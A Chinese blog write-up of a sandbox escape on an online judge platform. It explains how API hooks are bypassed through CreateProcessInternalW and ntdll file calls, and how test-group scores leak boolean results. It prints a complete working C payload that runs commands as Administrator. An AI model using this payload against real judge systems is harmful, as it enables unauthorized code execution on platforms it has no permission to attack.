---
translationKey: online-judge-sandbox-escape-rce
locale: zh-cn
routeSlug: online-judge-sandbox-escape-rce
title: 记在线判题平台沙箱逃逸：把分数当侧信道，从提交 C 代码到 Administrator RCE
excerpt: 从判题平台的 C 代码提交入口出发，绕开用户态 API hook 沙箱，把逐组评分当作布尔侧信道，最终以 Administrator 身份完成 RCE 的完整实战复盘。
author: A1right
seoTitle: 在线判题平台沙箱逃逸：用分数当侧信道打到 Administrator RCE
seoDescription: A1right 复盘在线判题平台沙箱逃逸实战：绕过 Win32 API hook，调用 CreateProcessInternalW 与 ntdll 读取文件，用分数做 4 位布尔侧信道，最终 Administrator RCE。
categoryKey: agent-pentest
category: WEB渗透测试
tags:
  - 沙箱逃逸
  - RCE
  - Windows
  - 判题平台
  - 侧信道
visibility: public
publishMode: now
publishedAt: 2026-12-20
updatedAt: 2026-12-20
cover: /images/uploads/online-judge-sandbox-escape-cover.jpg
coverAlt: 樱花树下少年背着少女的动漫插画
contentType: original
allowRepost: allow-with-attribution
pinned: false
draft: false
---
# 记在线判题平台沙箱逃逸：把分数当侧信道，从提交 C 代码到 Administrator RCE

# 01 沙箱与逃逸基础

## 什么是沙箱

![image-20261220222944112](/images/uploads/online-judge-sandbox-escape-01.png)

沙箱是一种“最小权限”隔离机制：进程只能访问规则明确允许的文件、网络或系统调用，其余默认拒绝。

沙箱（Sandbox）的本质是：**在不可信代码和真实系统之间加一层边界，限制代码能看到什么、能改什么、能执行什么。**

沙箱逃逸的本质，就是利用沙箱规则本身的缺陷、配置疏漏或底层漏洞，触达被禁止的资源。

判题沙箱是其中很典型的一类：平台把用户提交的源码编译成可执行文件，放到判题机上运行，然后比对程序输出。判题机需要防止提交的代码：

- 读判题机的敏感文件（配置、数据库密码、其他题目数据）
- 写持久化后门、改系统配置
- 启动其他进程、反弹 shell
- 访问网络、横向移动
- 绕开判题流程、作弊或攻击平台

**沙箱做得好不好，不看它「拦了多少 API」，看它把不可信代码限制在什么权限和什么边界内。**

<img src="/images/uploads/online-judge-sandbox-escape-02.png" alt="image-20261220223110334" style="zoom:50%;" />

### 隔离层级：从弱到强

把常见隔离手段按强度排一下：

| 层级 | 手段                               | 强度 | 说明                                                   |
| ---- | ---------------------------------- | ---- | ------------------------------------------------------ |
| L0   | 进程内 API hook（IAT/inline hook） | 最弱 | 只改 Win32 API 行为，换 ntdll 直调或内层导出就绕过     |
| L1   | 独立低权限账号 + 文件 ACL          | 中弱 | 限制可读文件，但账号内仍可执行、可读该账号有权限的一切 |
| L2   | Job Object / 受限令牌              | 中   | 限制进程树、内存、句柄、特权，但仍在同一内核命名空间   |
| L3   | 容器 / 轻量虚拟化                  | 中强 | 共享内核，有独立文件系统/网络命名空间                  |
| L4   | 虚拟机 / 独立主机                  | 强   | 内核隔离，需漏洞才能逃逸                               |
| L5   | 物理隔离 / 专用网络                | 最强 | 无网络互通                                             |

本案例的平台用的是 **L0**：一个跑在判题进程内的用户态 hook 层，而且被测代码以 `Administrator` 身份执行。所以它连「逃逸」都算不上真正突破隔离边界，只是**绕过一层函数过滤**。

### Hook 是什么？

![image-20261220223205446](/images/uploads/online-judge-sandbox-escape-03.png)

**Hook（钩子/挂钩）** 就是在某个函数调用路径上“插一脚”：在函数真正执行前或执行后，拦截它、观察参数、修改行为，甚至直接阻止。

### 典型 Hook 发生了什么

原本：

```
程序调用 CreateFileW
 → 直接执行系统读文件
```

被 Hook 后：

```
程序调用 CreateFileW
 → 跳到 hook 函数
 → hook 函数做检查/记录/改参数/拒绝
 → 如果放行，再调用真正的 CreateFileW
 → 继续执行
```

###  用户态 API hook 是怎么实现的

Windows 程序调用 `CreateFileA`、`CreateProcessA` 这类 Win32 API 时，中间会经过几层。用户态 hook 通常挂在这几层之一：

### IAT Hook（导入地址表 hook）

PE 文件加载时，Windows 加载器会把 DLL 导出的函数地址填进可执行文件的 IAT（Import Address Table）。程序里每次 `call [IAT 中的 CreateFileA]` 都会跳到真实地址。

IAT hook 的做法：运行时把 IAT 里 `CreateFileA` 那条记录改指向自己的函数。

```
原始 IAT:  CreateFileA -> kernel32!CreateFileA
hook 后:   CreateFileA -> my_hook_CreateFileA -> 判断参数 -> 放行或拦截
```

特点：

- 改的是调用方模块的 IAT，只对被 hook 的模块有效
- 用 `GetProcAddress(GetModuleHandle("kernel32.dll"), "CreateFileA")` 直接拿导出地址，绕过 IAT
- 换一个 DLL 导入同一个函数，也可能绕过（如果只 hook 了某一个模块的 IAT）

### DLL 是什么？

DLL = Dynamic Link Library，动态链接库，Windows 里装满可复用函数代码的文件，比如：

- `kernel32.dll`：`CreateFileA`、`CreateProcessA` 等系统 API
- `user32.dll`：窗口、消息相关
- `ntdll.dll`：更底层的系统调用封装

exe 程序通常自己不实现所有功能，而是**导入** DLL 里的函数来用。

###  IAT 是什么？

IAT = Import Address Table，**导入地址表**。

程序（exe 或 dll）里每调用一个外部 DLL 函数，比如 `CreateFileA`，编译后不是直接写死地址，而是：

```
call [IAT里CreateFileA那一项]
```

启动时 Windows 加载器把真正的函数地址填进这张表：

```
IAT[CreateFileA] = kernel32.dll 里 CreateFileA 的真实地址
```

于是程序调用时顺着表跳到真实函数。

# 02为什么按「函数名」拦截一定存在漏口

沙箱 hook 的通常是**常用 Win32 API**：

- 文件：`CreateFileA` / `CreateFileW` / `fopen`
- 进程：`CreateProcessA` / `CreateProcessW` / `system` / `WinExec`
- 网络：`WSAStartup` / `socket` / `connect`

但 Windows 的 API 是分层的，同一种能力通常有多个入口：

```
Win32 层（kernel32 / user32 / msvcrt）
   CreateFileA / fopen / CreateProcessA / system
        │
        ▼
NT 层（ntdll.dll，用户态到内核的边界）
   NtCreateFile / NtOpenFile / NtReadFile
   NtCreateUserProcess / NtWriteFile
        │
        ▼
内核（ntoskrnl.exe + 文件系统过滤驱动 + 对象管理器）
```

Win32 API 内部最终都是调用 ntdll 里的 `Nt*` / `Zw*` 函数，再通过 `syscall` / `sysenter` 进内核。

如果沙箱只 patch 了 Win32 层的几个函数，那么：

- 直接 `GetProcAddress("ntdll.dll", "NtOpenFile")` 调用 → 绕过文件 hook
- 直接调用 `kernel32!CreateProcessInternalW`（`CreateProcessA/W` 的内层实现）→ 绕过进程 hook
- 直接 `NtCreateFile` / `NtReadFile` → 绕过所有 Win32 文件过滤
- 极端情况下直接写 `syscall` 指令 → 连 ntdll 都不经过

**只要过滤依据是「函数名/函数入口」，换一个未被覆盖的同功能入口就天然绕过。**

# 03实战案例：判题沙箱 RCE

<img src="/images/uploads/online-judge-sandbox-escape-04.png" alt="image-20261220223228809" style="zoom:50%;" />

![image-20261220211106025](/images/uploads/online-judge-sandbox-escape-05.png)

我们注册之后进行登录

![image-20261220211624187](/images/uploads/online-judge-sandbox-escape-06.png)

可以发现作业里面有很多C语言的练习题，那我们很容易去想到这些代码会不会突破当前的位置，去执行一些系统命令呢？

![image-20261220221523797](/images/uploads/online-judge-sandbox-escape-07.png)

题目列表里 10 道题全是「Windows + VC + 编译整个文件夹内容」

这里我们选择其中一个题目进行演示

![image-20261220213509046](/images/uploads/online-judge-sandbox-escape-08.png)

## 题目 4 的测试组

### 满分 100 的代码

```c++
#include <stdio.h>

int main(void)
{
    long n;
    long p;
    int i;

    if (scanf("%ld", &n) != 1)
        return 0;

    p = n;
    for (i = 1; i <= 5; i++) {
        if (i > 1)
            printf(" ");
        printf("%ld", p);
        p *= n;
    }
    printf("\n");
    return 0;
}
```

这份代码对 `2 / 0 / 73 / -73` 都输出正确结果，5 组全过，总分 100，`scoredetail` 没有任何「扣分」行。

### 只扣 20 分的代码（只在输入 73 那组故意输出错误）

```c
#include <stdio.h>

int main(void)
{
    long n;
    long p;
    int i;

    if (scanf("%ld", &n) != 1)
        return 0;

    /* 输入 73 时故意输出错误答案，让这一组扣 20 分 */
    if (n == 73) {
        printf("0\n");
        return 0;
    }

    p = n;
    for (i = 1; i <= 5; i++) {
        if (i > 1)
            printf(" ");
        printf("%ld", p);
        p *= n;
    }
    printf("\n");
    return 0;
}
```

提交后 `scoredetail` 应该出现一条：

```
扣分:20 When test group(3) step(1),the input is (73), time out.
```

其他 4 组（输入 `2` 两组、`0` 一组、`-73` 一组）正常，所以总分 80。

![image-20261220213945005](/images/uploads/online-judge-sandbox-escape-09.png)

题目 4 有 5 个测试组，去重后共 4 种输入： 

| 输入 n | 正确输出                                |
| ------ | --------------------------------------- |
| 2      | `2 4 8 16 32`                           |
| 0      | `0 0 0 0 0`                             |
| 73     | `73 5329 389017 28398241 2073071593`    |
| -73    | `-73 5329 -389017 28398241 -2073071593` |

输入 `2` 出现两次，所以共 5 组，每组 20 分，总分 100。

- 输出正确 → 该组满分，无扣分记录
- 输出错误 → 该组扣 20 分，`scoredetail` 页面出现：

```
扣分:20 When test group(N) step(1),the input is (X), time out.
```

- 判题机**不回显程序 stdout/stderr**，但 `GET /aptat/assignment/scoredetail?assignmentid=<aid>` 会展示扣分详情。

判题机运行你提交的程序时，把 stdout 重定向到管道或文件，然后拿它跟标准答案逐字比对——**但不会把 stdout 内容显示给你**。你能看到的只有它算出来的分数（以及 `scoredetail` 里按组列出的扣分）。同理，`stderr`（标准错误）你通常也看不到。

所以「判题机不回显 stdout」的意思是：你 `printf` 了 `whoami` 的结果也没用，网页上看不到；只能靠分数间接判断。

### 把 4 个布尔条件绑到 4 个输入

payload 的核心框架：

```c
int main() {
    int n;
    if (scanf("%d", &n) != 1) return 0;
    int hit = 0;

    if (n == 2)   hit = cond1();   // 布尔条件 1
    if (n == 0)   hit = cond2();   // 布尔条件 2
    if (n == 73)  hit = cond3();   // 布尔条件 3
    if (n == -73) hit = cond4();   // 布尔条件 4

    if (hit) {
        long p = n; int i;
        for (i = 1; i <= 5; i++) {
            if (i > 1) printf(" ");
            printf("%ld", p);
            p *= n;
        }
        printf("\n");
    } else {
        printf("0\n");
    }
    return 0;
}
```

原理：

- 每个条件为真 → 程序输出该输入的正确答案 → 该组满分
- 条件为假 → 输出 `0` → 该组扣 20 分
- 一次提交 = **4 个并发布尔查询**
- 查询 `scoredetail`，哪组出现扣分就说明对应条件为假，没出现扣分就为真

**利用判题机“逐组打分”的规则，把程序里想知道的 4 个判断结果，变成 4 组分数扣不扣。**

## 代码在做什么

```
if (n == 2)   hit = cond1();
if (n == 0)   hit = cond2();
if (n == 73)  hit = cond3();
if (n == -73) hit = cond4();
```

程序每次被运行时，从 `scanf("%d", &n)` 读到不同的 n。不同 n 走进不同分支，执行不同的 `cond` 函数。

`cond1()` 到 `cond4()` 就是**你真正想问的 4 个问题**，返回 1（真）或 0（假）。比如：

```
int cond1(void) { return CreateProcessInternalW("cmd /c exit 0") == 0; }  /* 能创建进程吗 */
int cond2(void) { return 能写文件吗; }
int cond3(void) { return 读回的文件里有 administrator 吗; }
int cond4(void) { return 某个字节是不是 R; }
```

然后：

```
if (hit) {
    /* 输出这一组 n 的正确答案，比如 n=73 就输出 73 5329 389017 28398241 2073071593 */
} else {
    printf("0\n");   /* 输出错误答案 */
}
```

- `hit` 为 1 → 输出正确答案 → **这组不扣分**
- `hit` 为 0 → 输出 `0` → **这组扣 20 分**

### cond1 只是个判断，怎么会输出 `2 4 8 16 32`？

因为**判断和输出不是两回事**。看代码结构：

```
if (n == 2)   hit = cond1();   // 只负责把「真/假」存进 hit，返回 1 或 0

if (hit) {
    // 这一整段是「条件为真时的输出器」：打印 n 的 1~5 次方
    long p = n; int i;
    for (i = 1; i <= 5; i++) {
        if (i > 1) printf(" ");
        printf("%ld", p);
        p *= n;
    }
    printf("\n");
} else {
    printf("0\n");             // 条件为假时的输出
}
```

所以当输入是 `2`、`cond1()` 返回 1 时，`hit=1`，程序就走 `if(hit)` 那个循环，把 n=2 的 1~5 次方打印出来：`2 4 8 16 32`。

**`cond1` 本身不输出任何东西，它只返回 0/1，决定走 `if(hit)` 还是 `else`。**

### 于是「扣不扣分」就变成了「条件真假」

以一次真实查询为例（测 RCE 的 4 个条件）：

| 组   | 输入 | 走的分支                       | 如果条件真             | 如果条件假   | 你从 scoredetail 看到    |
| ---- | ---- | ------------------------------ | ---------------------- | ------------ | ------------------------ |
| 1    | 2    | cond1：cmd exit 0 成功？       | 输出 2 4 8 16 32 不扣  | 输出 0 扣 20 | 输入 2 没扣 → cond1 真   |
| 2    | 0    | cond2：whoami 重定向成功？     | 输出 0 0 0 0 0 不扣    | 扣 20        | 输入 0 扣了 → cond2 假   |
| 3    | 73   | cond3：读回含 administrator？  | 输出 73 5329 ... 不扣  | 扣 20        | 输入 73 没扣 → cond3 真  |
| 4    | -73  | cond4：echo RPTMARK 首字节 R？ | 输出 -73 5329 ... 不扣 | 扣 20        | 输入 -73 没扣 → cond4 真 |
| 5    | 2    | 和组 1 同一个分支              | 同上                   | 同上         | 同步                     |

# 04RCE Payload 完整源码

以下为实测通过的完整源码（`v3f.c`），提交到 task.id=4 后 scorer 无扣分（aid 2271736）。

```c
#include <stdio.h>
#include <windows.h>
#include <string.h>
#include <wchar.h>

typedef LONG (__stdcall *PFN_OPEN)(PHANDLE,unsigned long,void*,void*,unsigned long,unsigned long);
typedef LONG (__stdcall *PFN_READ)(HANDLE,void*,void*,void*,void*,void*,unsigned long,void*,void*);
typedef BOOL (__stdcall *PFN_CPIW)(HANDLE,const wchar_t*,wchar_t*,void*,void*,BOOL,unsigned long,void*,const wchar_t*,void*,void*,void*);

struct my_us { unsigned short Length; unsigned short MaximumLength; wchar_t* Buffer; };
struct my_oa { unsigned long Length; void* RootDirectory; void* ObjectName; unsigned long Attributes; void* SecurityDescriptor; void* SecurityQualityOfService; };

static char g_list[16384];

static void mk_oa(const char* path, wchar_t* wpath, struct my_us* us, struct my_oa* oa){
    wchar_t raw[512];
    int i;
    MultiByteToWideChar(0,0,path,-1,raw,512);
    wcscpy(wpath,L"\\??\\");
    wcscat(wpath,raw);
    for(i=0; wpath[i]; i++) if(wpath[i]==L'/') wpath[i]=L'\\';
    us->Buffer=wpath;
    us->Length=(unsigned short)(wcslen(wpath)*2);
    us->MaximumLength=(unsigned short)(us->Length+2);
    oa->Length=sizeof(*oa);
    oa->RootDirectory=0;
    oa->ObjectName=us;
    oa->Attributes=0x40;
    oa->SecurityDescriptor=0;
    oa->SecurityQualityOfService=0;
}
static HANDLE nt_open0(const char* path, unsigned long opts){
    wchar_t wpath[520];
    struct my_us us;
    struct my_oa oa;
    HANDLE h;
    struct { LONG Status; void* Information; } iosb;
    PFN_OPEN fn;
    mk_oa(path,wpath,&us,&oa);
    h=(HANDLE)-1;
    iosb.Status=0; iosb.Information=0;
    fn=(PFN_OPEN)GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtOpenFile");
    if(!fn) return (HANDLE)-1;
    if(fn(&h,0x80000000,&oa,&iosb,7,opts)<0) return (HANDLE)-1;
    return h;
}
static int nt_read_all(const char* path, char* buf, int maxlen){
    HANDLE h;
    __int64 off;
    struct { LONG Status; void* Information; } iosb;
    PFN_READ fn;
    h=nt_open0(path,0);
    if(h==(HANDLE)-1) return -1;
    iosb.Status=0; iosb.Information=0;
    off=0;
    fn=(PFN_READ)GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtReadFile");
    if(!fn){ CloseHandle(h); return -2; }
    if(fn(h,0,0,0,&iosb,buf,(unsigned long)maxlen,&off,0)==0){
        int got=(int)(long)iosb.Information;
        CloseHandle(h);
        return got;
    }
    CloseHandle(h);
    return -3;
}
static int spawn_internalw(const char* cmdline){
    wchar_t wbuf[512];
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    PFN_CPIW fn;
    DWORD wr;
    DWORD code;
    MultiByteToWideChar(0,0,cmdline,-1,wbuf,512);
    ZeroMemory(&si,sizeof(si));
    si.cb=sizeof(si);
    fn=(PFN_CPIW)GetProcAddress(GetModuleHandleA("kernel32.dll"),"CreateProcessInternalW");
    if(!fn) return -9999;
    if(!fn(0,0,wbuf,0,0,0,0,0,0,&si,&pi,0)) return -(1000+(int)GetLastError());
    wr=WaitForSingleObject(pi.hProcess,2000);
    code=9999;
    if(wr==WAIT_OBJECT_0) GetExitCodeProcess(pi.hProcess,&code); else code=8888;
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return (int)code;
}
static int ci(const char* h,const char* n){
    int l;
    const char* p;
    if(!h||!n) return 0;
    l=(int)strlen(n);
    for(p=h;*p;p++) if(_strnicmp(p,n,l)==0) return 1;
    return 0;
}
int main(){
    int n;
    int hit;
    if(scanf("%d",&n)!=1) return 0;
    hit=0;
    if(n==2)   hit=(spawn_internalw("cmd /c exit 0")==0);
    if(n==0)   hit=(spawn_internalw("cmd /c whoami > zzqa_rpt1.txt")==0);
    if(n==73)  hit=(spawn_internalw("cmd /c whoami > zzqa_rpt1.txt")==0 && nt_read_all("C:/tester/zzqa_rpt1.txt",g_list,8000)>0 && ci(g_list,"administrator"));
    if(n==-73) hit=(spawn_internalw("cmd /c echo RPTMARK > zzqa_rpt2.txt")==0 && nt_read_all("C:/tester/zzqa_rpt2.txt",g_list,8000)>0 && g_list[0]==82);
    if(hit){ long p=n; int i; for(i=1;i<=5;i++){ if(i>1) printf(" "); printf("%ld",p); p*=n; } printf("\n"); }
    else printf("0\n");
    return 0;
}
```

## 四个条件设计

| 分支    | 命令 / 检查                                             | 验证内容                   |
| ------- | ------------------------------------------------------- | -------------------------- |
| `n=2`   | `cmd /c exit 0` 退出码 == 0                             | 进程创建成功               |
| `n=0`   | `cmd /c whoami > zzqa_rpt1.txt` 成功                    | 子进程能写文件             |
| `n=73`  | 读回 `zzqa_rpt1.txt` 含 `administrator`                 | 命令输出真实、账号为管理员 |
| `n=-73` | `echo RPTMARK > zzqa_rpt2.txt`，读回首字节 == 82（'R'） | 任意命令 + 文件内容回读    |

这份 payload 拿到 100 分（`scoredetail` 没有任何扣分行），含义是：**4 个条件全部为真，也就是“判题沙箱绕过 → RCE”整条链完整闭合，且执行身份是 Administrator。**

把 5 个测试组拆开看：

| 组   | 输入 | 代码执行的分支                                               | 为真说明什么                                                 |
| :--- | :--- | :----------------------------------------------------------- | :----------------------------------------------------------- |
| 1、5 | 2    | `spawn_internalw("cmd /c exit 0")==0`                        | `CreateProcessInternalW` 调用成功，子进程 `cmd.exe` 真的被创建、执行并正常退出（退出码 0）→ **进程创建绕过成功** |
| 2    | 0    | `spawn_internalw("cmd /c whoami > zzqa_rpt1.txt")==0`        | `cmd /c` 执行成功，`whoami` 的输出被重定向写入文件 → **任意命令执行 + 写文件成功** |
| 3    | 73   | 读回 `C:/tester/zzqa_rpt1.txt`，检查含 `administrator`       | ① `NtOpenFile(OpenOptions=0)`+`NtReadFile` 绕过了 `CreateFileA`/`fopen` 的 hook，读回文件成功；② 文件内容含 `administrator` → **判题机进程身份是 Administrator** |
| 4    | -73  | `echo RPTMARK > zzqa_rpt2.txt`，读回后首字节 == `R`（ASCII 82） | 任意命令 + 任意文件内容回读正确 → **排除“文件为空/读回的是旧文件”的巧合**，并再验证一次文件读取链 |

![image-20261220215504195](/images/uploads/online-judge-sandbox-escape-10.png)

最后是100分，完成rce

# 05漏洞链全貌

```
学生账号登录
   │
   ├─ 提交 C 源码到 task.id=4（multipart 上传）
   │
   ▼
判题机：MSVC 编译 → 在沙箱中运行 → 比对 stdout 与标准答案 → 返回分数
   │
   ├─ 沙箱 hook：CreateProcessA/W、system、WinExec、CreateFileA、fopen、WSAStartup
   ├─ 沙箱漏口：CreateProcessInternalW 未 hook、ntdll 文件 API 未 hook
   │
   ▼
Payload 用 CreateProcessInternalW 启动 cmd.exe（Administrator）
   │
   ▼
判题机不回显 stdout → 用「分数」做 4 位并发布尔 oracle
   │
   ▼
逐字符 dump 回读 whoami → win-d845drb6vgo\administrator
```

# 06总结：

学生账号登录后，正常功能是提交 C 源码：

1. 判题机将源码编译成 exe；
2. 用 5 组测试输入（去重后 `2 / 0 / 73 / -73`，`2` 重复一次）分别运行程序；
3. 拿程序 stdout 与标准答案比对：
   - 输出正确 → 该组不扣分
   - 输出错误 → 该组扣 20 分（5 组共 100 分）
4. 判题机**不回显 stdout**，但 `scoredetail` 页面会按组显示扣分：

​	扣分:20 When test group(N) step(1),the input is (X), time out.

​	4 个布尔判断绑 4 个输入

| 分支       | 条件    | 条件为真                             | 条件为假         |
| ---------- | ------- | ------------------------------------ | ---------------- |
| `n == 2`   | `cond1` | 输出 `2 4 8 16 32` → 不扣分          | 输出 `0` → 扣 20 |
| `n == 0`   | `cond2` | 输出 `0 0 0 0 0` → 不扣分            | 输出 `0` → 扣 20 |
| `n == 73`  | `cond3` | 输出 `73 5329 389017 ...` → 不扣分   | 输出 `0` → 扣 20 |
| `n == -73` | `cond4` | 输出 `-73 5329 -389017 ...` → 不扣分 | 输出 `0` → 扣 20 |

- 一次提交 = **4 个并发布尔查询**
- 查 `scoredetail`：哪组出现扣分 → 对应条件为假；没扣分 → 为真

验证链

用这套 oracle 依次验证 4 个条件：

1. `CreateProcessInternalW("cmd /c exit 0")` 成功 → 能绕过 `CreateProcessA/W` hook
2. `cmd /c whoami > zzqa_rpt1.txt` 成功 → 子进程能执行命令并重定向写文件
3. 读回 `zzqa_rpt1.txt` 含 `administrator` → ntdll 读文件绕过成功，且进程身份是 Administrator
4. `echo RPTMARK > zzqa_rpt2.txt`，读回首字节 `R` → 任意命令 + 文件内容回读可信

**4 个条件全真 = 判题机以 `Administrator` 身份执行了任意命令，RCE 成立。**
